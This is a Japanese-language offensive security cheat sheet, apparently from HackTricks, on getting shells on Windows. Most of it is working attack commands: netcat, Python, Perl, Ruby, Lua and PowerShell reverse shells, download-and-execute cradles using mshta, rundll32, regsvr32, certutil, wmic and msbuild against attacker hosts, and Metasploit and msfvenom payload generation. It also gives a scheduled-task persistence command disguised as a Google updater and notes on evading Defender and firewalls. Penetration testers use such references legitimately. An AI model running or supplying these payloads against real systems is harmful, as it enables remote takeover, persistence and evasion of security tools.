# <span class="translation-source-anchor" id="shells---windows"></span>シェル - Windows

{{#include ../../banners/hacktricks-training.md}}

## LOLbas

[lolbas-project.github.io](https://lolbas-project.github.io/)のページはWindows向けで、Linux向けの[https://gtfobins.github.io/](https://gtfobins.github.io/)と同様です。<sup>[[13]](#references)[[14]](#references)</sup>
Windowsでは、プロセスのセキュリティにアクセストークンと特権を使用し、また、Windows 11にはオプションの`sudo`コマンドも含まれています。<sup>[[11]](#references)[[12]](#references)</sup>一部の**バイナリ**が、**どのように**悪用されて、**任意のコードを実行する**などの予期しない操作を行う可能性があるかを知っておくと役立ちます。<sup>[[13]](#references)</sup>

以下にまとめた基本的なWindows向けリバースシェルのペイロードは、HighOn.CoffeeおよびPayloadsAllTheThingsのチートシートにも記載されています。対象に合わせてパスやインストール済みのインタープリターを調整してください。<sup>[[1]](#references)[[4]](#references)</sup>

## NC

```bash
nc.exe -e cmd.exe <Attacker_IP> <PORT>
```

## NCAT

被害者

```
ncat.exe <Attacker_IP> <PORT>  -e "cmd.exe /c (cmd.exe  2>&1)"
#Encryption to bypass firewall
ncat.exe <Attacker_IP> <PORT eg.443> --ssl -e "cmd.exe /c (cmd.exe  2>&1)"
```

攻撃者

```
ncat -l <PORT>
#Encryption to bypass firewall
ncat -l <PORT eg.443> --ssl
```

## SBD

**[sbd](https://www.kali.org/tools/sbd/)は、移植性と安全性に優れたNetcatの代替ツールです**》。Unix系システムとWin32で動作します。強力な暗号化、プログラムの実行、送信元ポートのカスタマイズ、継続的な再接続などの機能を備え、sbdはTCP/IP通信のための汎用性の高いソリューションを提供します。Windowsユーザーは、Kali Linuxディストリビューションのsbd.exeバージョンを、Netcatの信頼できる代替として使用できます。<sup>[[15]](#references)</sup>

```bash
# Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444


# Atackers
sbd 10.10.10.10 4444
id
uid=0(root) gid=0(root) groups=0(root)
```

## Python

```bash
#Windows
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

```bash
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
#Windows
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

```bash
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSH

攻撃者（Kali）

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port> #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port2> #Here yo will be able to get the response
```

被害者

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## PowerShell

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

ネットワーク呼び出しを実行するプロセス：**powershell.exe**\
ディスクに書き込まれるペイロード：**なし**（_少なくとも、procmonを使って確認できた範囲では見つかりませんでした!_）。<sup>[[5]](#references)</sup>

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

ネットワーク呼び出しを実行するプロセス：**svchost.exe**\
ディスクに書き込まれるペイロード：**WebDAVクライアントのローカルキャッシュ**。<sup>[[5]](#references)</sup>

**一言で言うと：**

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**このドキュメントの末尾で、さまざまな PowerShell シェルについて詳しく説明します**

## Mshta

- [こちら](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)から。<sup>[[5]](#references)</sup>

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

```bash
mshta http://webserver/payload.hta
```

```bash
mshta \\webdavserver\folder\payload.hta
```

#### <span class="translation-source-anchor" id="example-of-hta-psh-reverse-shell-use-hta-to-download-and-execute-ps-backdoor"></span>**hta-psh リバースシェルの例（hta を使って PS バックドアをダウンロードして実行）**

```xml
 <scRipt language="VBscRipT">CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"</scRipt>
```

**hta ステージャーを使えば、Koadic のゾンビを簡単にダウンロードして実行できます**。<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="hta-example"></span>hta の例

[**こちら**](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)から。<sup>[[7]](#references)</sup>

```xml
<html>
<head>
<HTA:APPLICATION ID="HelloExample">
<script language="jscript">
        var c = "cmd.exe /c calc.exe";
        new ActiveXObject('WScript.Shell').Run(c);
</script>
</head>
<body>
<script>self.close();</script>
</body>
</html>
```

#### **mshta - sct**

[**こちら**](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)から。<sup>[[8]](#references)</sup>

```xml
<?XML version="1.0"?>
<!-- rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";o=GetObject("script:http://webserver/scriplet.sct");window.close();  -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:http://webserver/scriplet.sct"")")) -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:C:\local\path\scriptlet.sct"")")) -->
<scriptlet>
<public>
</public>
<script language="JScript">
<![CDATA[
    var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
]]>
</script>
</scriptlet>
```

#### **Mshta - Metasploit**

```bash
use exploit/windows/misc/hta_server
msf exploit(windows/misc/hta_server) > set srvhost 192.168.1.109
msf exploit(windows/misc/hta_server) > set lhost 192.168.1.109
msf exploit(windows/misc/hta_server) > exploit
```

```bash
Victim> mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta #The file name is given in the output of metasploit
```

**Defender に検出される**

## **Rundll32**

[**DLL の Hello World の例**](https://github.com/carterjones/hello-world-dll)

- [こちら](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)から。<sup>[[5]](#references)</sup>

```bash
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

```bash
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

**Defender に検出される**

**Rundll32 - sct**

[mshta - sct](#mshta-sct)のセクションにあるスクリプトレットを再利用します。先頭のコメントには、対応する`rundll32.exe`ランチャーが記載されています。<sup>[[8]](#references)</sup>

#### **Rundll32 - Metasploit**

```bash
use windows/smb/smb_delivery
run
#You will be given the command to run in the victim: rundll32.exe \\10.2.0.5\Iwvc\test.dll,0
```

**Rundll32 - Koadic**

```bash
use stager/js/rundll32_js
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
#Koadic will tell you what you need to execute inside the victim, it will be something like:
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();
```

## Regsvr32

- [こちら](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)から。<sup>[[5]](#references)</sup>

```bash
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

**Defender に検出される**

#### <span class="translation-source-anchor" id="regsvr32--arbitrary-dll-export-with-i-argument-gatekeeping--persistence"></span>Regsvr32 – /i 引数を使った任意の DLL エクスポート（ゲートキーピングと永続化）

リモートのスクリプトレット（`scrobj.dll`）を読み込むほか、`regsvr32.exe`はローカルDLLを読み込み、その`DllRegisterServer`/`DllUnregisterServer`エクスポートを呼び出します。カスタムローダーは、署名済みのLOLBinに紛れ込ませながら任意のコードを実行するために、これを頻繁に悪用します。実環境で確認された手口に関する2つのメモ：<sup>[[6]](#references)</sup>

- 実行条件の制限：特定のスイッチが`/i:<arg>`経由で渡されないとDLLが終了します。たとえば、Chromiumのレンダラープロセスの子プロセスを装うための`/i:--type=renderer`などです。これにより、誤実行を減らし、サンドボックスを困難にします。
- 永続化：サイレントかつ高い権限で、必要な`/i`引数を付けてDLLを実行するよう`regsvr32`をスケジュールし、アップデーターのタスクを装います：
  ```powershell
  Register-ScheduledTask \
    -Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\<name>.dll\"") \
    -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) \
    -TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' \
    -TaskPath '\\GoogleSystem\\GoogleUpdater' \
    -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) \
    -RunLevel Highest
  ```

関連項目：ClickFixのクリップボードからPowerShellへの亜種。JSローダーを配置し、後に`regsvr32`で永続化します。<sup>[[6]](#references)</sup>
{{#ref}}
../../generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.md
{{#endref}}


[**こちら**](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)。<sup>[[9]](#references)</sup>

```html
<?XML version="1.0"?>
<!-- regsvr32 /u /n /s /i:http://webserver/regsvr32.sct scrobj.dll -->
<!-- regsvr32 /u /n /s /i:\\webdavserver\folder\regsvr32.sct scrobj.dll -->
<scriptlet>
<registration
    progid="PoC"
    classid="{10001111-0000-0000-0000-0000FEEDACDC}" >
    <script language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        ]]>
</script>
</registration>
</scriptlet>
```

#### **Regsvr32 - Metasploit**

```bash
use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
#You will be given the command to run in the victim: regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll
```

**ステージャーのregsvrを使えば、Koadicのゾンビを非常に簡単にダウンロードして実行できます**。<sup>[[3]](#references)</sup>

## Certutil

- [こちら](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)。<sup>[[5]](#references)</sup>

B64dllをダウンロードしてデコードし、実行します。<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

B64exeをダウンロードしてデコードし、実行します。<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

**Defenderによって検出**

## **Cscript/Wscript**

```bash
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

**Cscript - Metasploit**

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

**Defenderによって検出**

## PS-Bat

```bash
\\webdavserver\folder\batchfile.bat
```

ネットワーク通信を行うプロセス：**svchost.exe**\
ディスクに書き込まれたペイロード：**WebDAVクライアントのローカルキャッシュ**。<sup>[[5]](#references)</sup>

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

```bash
\\10.8.0.3\kali\shell.bat
```

**Defenderによって検出**

## **MSIExec**

攻撃者

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

Victim:

```
victim> msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

**検出済み**

## **Wmic**

- [こちらから](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)。<sup>[[5]](#references)</sup>

```bash
wmic os get /format:"https://webserver/payload.xsl"
```

XSLファイルの例は[こちらから](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)。<sup>[[10]](#references)</sup>

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="placeholder" version="1.0">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo IEX(New-Object Net.WebClient).DownloadString('http://10.2.0.5/shell.ps1') | powershell -noprofile -");
        ]]>
    </ms:script>
</stylesheet>
```

**検出されず**

**ステージャーwmicを使えば、Koadicのゾンビをとても簡単にダウンロードして実行できます**。<sup>[[3]](#references)</sup>

## Msbuild

- [こちらから](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)。<sup>[[5]](#references)</sup>

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

このプロジェクトでは、アプリケーションのホワイトリストと`powershell.exe`の制限を回避し、PowerShell風のシェルを提供できるPowerShellホストとしてMSBuildShellについて説明しています。<sup>[[16]](#references)</sup>\
これをダウンロードして実行するだけです: [https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj](https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj)。<sup>[[16]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

**検出されず**

悪意のあるC#プロジェクトは、誰かが明示的に`MSBuild.exe`を実行したりプロジェクトをビルドしたりする前に、Visual Studioで開いたときに[MSBuildのデザイン時ターゲットを実行する](../../desktop-application-security/visual-studio-project-msbuild-execution.md)こともできます。<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="precompiled-net-tasks"></span>事前コンパイル済み.NETタスク

プロジェクトにインラインC#を埋め込む代わりに、`UsingTask`で**事前コンパイル済みタスクDLL**を登録します。<sup>[[29]](#references)</sup>参照先のクラスは`Microsoft.Build.Framework.ITask`を実装する必要があります。一般的には`Microsoft.Build.Utilities.Task`を継承し、`Execute()`をオーバーライドします。任意の.NET DLLでは不十分です。<sup>[[30]](#references)</sup>

Netskopeは、ユーザーが書き込み可能なディレクトリに、次のプロジェクトファイル（`NovosUpdater.csproj`）、名前を変更したMicrosoft署名済み.NET Framework MSBuild実行ファイル（`NovosUpdater.exe`）、およびそのタスクDLLを配置した事例を文書化しました。このターゲットは、インラインの`CodeTaskFactory`本体を使わずに、DLLに実装されたタスクを呼び出します。<sup>[[31]](#references)</sup>

```xml
<?xml version="1.0" encoding="utf-8"?>
<Project DefaultTargets="Default" ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <UsingTask TaskName="PhoneNumbers.Internal.DelegatingHandler" AssemblyFile="PhoneNumbers.dll" Runtime="CLR4" Architecture="*" />
  <Target Name="Default">
    <DelegatingHandler />
  </Target>
</Project>
```

文書化されている呼び出しでは、名前を変更したMSBuild実行ファイルを使用します:<sup>[[31]](#references)</sup>

```cmd
NovosUpdater.exe /nologo NovosUpdater.csproj /nodereuse:false
```

**アセンブリの読み込み:** 相対パスの`AssemblyFile`は、`UsingTask`を宣言しているプロジェクトファイルまたはターゲットファイルのディレクトリを基準に解決され、**シェルのカレントディレクトリは基準になりません**。登録しただけではアセンブリは読み込まれません。MSBuildはタスクが初めて使われたときに読み込みます。<sup>[[29]](#references)</sup>

**ランタイムとアーキテクチャ:** `Runtime="CLR4"`には.NET Framework版のMSBuildが必要です。`dotnet build`で使われる.NET版のMSBuildでは、`CLR4`タスクを実行できません。実行中のエンジンが指定されたランタイムまたはアーキテクチャの要件を満たさない場合、MSBuildはタスクをプロセス内で実行せず、別のタスクホストプロセスを使用することがあります。<sup>[[29]](#references)</sup>

## **CSC**

被害者のマシンでC#コードをコンパイルします。<sup>[[17]](#references)[[18]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

基本的なC#リバースシェルは、こちらからダウンロードできます: [https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc](https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc)

**検出されず**

## **Regasm/Regsvc**

- [こちらから](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)。<sup>[[5]](#references)</sup>

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

**試していません**

[**https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182**](https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182).<sup>[[2]](#references)</sup>

## Odbcconf

- [こちらから](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)。<sup>[[5]](#references)</sup>

```bash
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

**試していません**

[**https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2**](https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="powershell-shells"></span>PowerShell シェル

### PS-Nishang

[https://github.com/samratashok/nishang](https://github.com/samratashok/nishang)

**Shells**フォルダーには、さまざまなシェルがあります。Invoke-_PowerShellTcp.ps1_ をダウンロードして実行するには、スクリプトのコピーを作成し、ファイルの末尾に次を追加します。<sup>[[19]](#references)</sup>

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

Webサーバーでスクリプトの配信を開始し、被害者側で実行します。<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

Defenderは、これを悪意のあるコードとして検出しません（現時点では、2019年3月4日）。

**TODO: Nishangの他のシェルを確認する**

### **PS-Powercat**

[**https://github.com/besimorhino/powercat**](https://github.com/besimorhino/powercat)

ダウンロードしてWebサーバーを起動し、リスナーを起動して、被害者側で実行します。<sup>[[22]](#references)</sup>

```
 powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Defenderは、これを悪意のあるコードとして検出しません（現時点では、2019年3月4日）。

**powercatが提供するその他のオプション：**

バインドシェル、リバースシェル（TCP、UDP、DNS）、ポート転送、アップロード／ダウンロード、ペイロードの生成、ファイルの配信など。<sup>[[22]](#references)</sup>

```
Serve a cmd Shell:
    powercat -l -p 443 -e cmd
Send a cmd Shell:
    powercat -c 10.1.1.1 -p 443 -e cmd
Send a powershell:
    powercat -c 10.1.1.1 -p 443 -ep
Send a powershell UDP:
    powercat -c 10.1.1.1 -p 443 -ep -u
TCP Listener to TCP Client Relay:
    powercat -l -p 8000 -r tcp:10.1.1.16:443
Generate a reverse tcp payload which connects back to 10.1.1.15 port 443:
    powercat -c 10.1.1.15 -p 443 -e cmd -g
Start A Persistent Server That Serves a File:
    powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

[https://github.com/EmpireProject/Empire](https://github.com/EmpireProject/Empire)

PowerShellランチャーを作成してファイルに保存し、ダウンロードして実行します。<sup>[[23]](#references)[[26]](#references)[[27]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

**悪意のあるコードとして検出**

### MSF-Unicorn

[https://github.com/trustedsec/unicorn](https://github.com/trustedsec/unicorn)

unicornを使って、MetasploitバックドアのPowerShell版を作成します。<sup>[[24]](#references)</sup>

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
```

作成したリソースを使ってmsfconsoleを起動します。<sup>[[24]](#references)</sup>

```
msfconsole -r unicorn.rc
```

_powershell_attack.txt_ ファイルを配信するWebサーバーを起動し、被害者側で実行します:<sup>[[24]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

**悪意のあるコードとして検出**

## <span class="translation-source-anchor" id="more"></span>詳細

[PS>Attack](https://github.com/jaredhaight/PSAttack) 攻撃用PSモジュールがいくつか事前に読み込まれたPSコンソール（暗号化済み）\
[https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f9](https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f93c)[\
WinPWN](https://github.com/SecureThisShit/WinPwn) 攻撃用PS モジュールとプロキシ検出（IEX）。<sup>[[25]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [リバースシェルのチートシート：PHP、ASP、Netcat、Bash、Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Arno0xのGitHub Gist](https://gist.github.com/Arno0x)
- [3] [Koadic – COMコマンド＆コントロールフレームワーク](https://www.hackingarticles.in/koadic-com-command-control-framework/)
- [4] [リバースシェルのチートシート - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [リモートペイロードをダウンロードして任意のコードを実行するWindowsワンライナー](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)
- [6] [Check Point Research – Pure Curtainの裏側：RATからビルダー、そしてコーダーへ](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [7] [calc.hta – HTAリバース実行の例（Arno0xのGist）](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)
- [8] [scriptlet.sct – mshta/rundll32スクリプトレットの例（Arno0xのGist）](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)
- [9] [regsvr32.sct – Regsvr32スクリプトレットの例（Arno0xのGist）](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)
- [10] [wmic.xsl – WMIC XSLスタイルシートの例（Arno0xのGist）](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)
- [11] [アクセストークン – Win32アプリ（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [12] [Windows向けSudo（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/advanced-settings/sudo/)
- [13] [LOLBAS](https://lolbas-project.github.io/)
- [14] [GTFOBins](https://gtfobins.github.io/)
- [15] [sbd | Kali Linuxツール](https://www.kali.org/tools/sbd/)
- [16] [MSBuildShell](https://github.com/Cn33liz/MSBuildShell)
- [17] [コンパイラオプション – 言語機能ルール（Microsoft Learn）](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/language)
- [18] [コンパイラオプション – 出力オプション（Microsoft Learn）](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/output)
- [19] [Nishang](https://github.com/samratashok/nishang)
- [20] [Invoke-WebRequest（Microsoft Learn）](https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-5.1)
- [21] [Invoke-Expression（Microsoft Learn）](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5)
- [22] [powercat](https://github.com/besimorhino/powercat)
- [23] [Empire（アーカイブ済みリポジトリ）](https://github.com/EmpireProject/Empire)
- [24] [Unicorn](https://github.com/trustedsec/unicorn)
- [25] [WinPwn](https://github.com/SecureThisShit/WinPwn)
- [26] [Empire Wiki](https://bc-security.gitbook.io/empire-wiki/)
- [27] [multi_generate_agent | エンパイアWiki](https://bc-security.gitbook.io/empire-wiki/stagers/multi_generate_agent)
- [28] [Unit 42 - Blinderトンネルキャンペーン、イラクのインフラを標的に](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [29] [Microsoft Learn - UsingTask 要素（MSBuild）](https://learn.microsoft.com/en-us/visualstudio/msbuild/usingtask-element-msbuild?view=visualstudio)
- [30] [Microsoft Learn - MSBuild のタスクを作成する](https://learn.microsoft.com/en-us/visualstudio/msbuild/task-writing?view=visualstudio)
- [31] [Netskope Threat Labs - PavinLoaderの新たなチェーンの内部](https://threatlabs.netskope.com/blog/2026/11/inside-pavinloader)

{{#include ../../banners/hacktricks-training.md}}
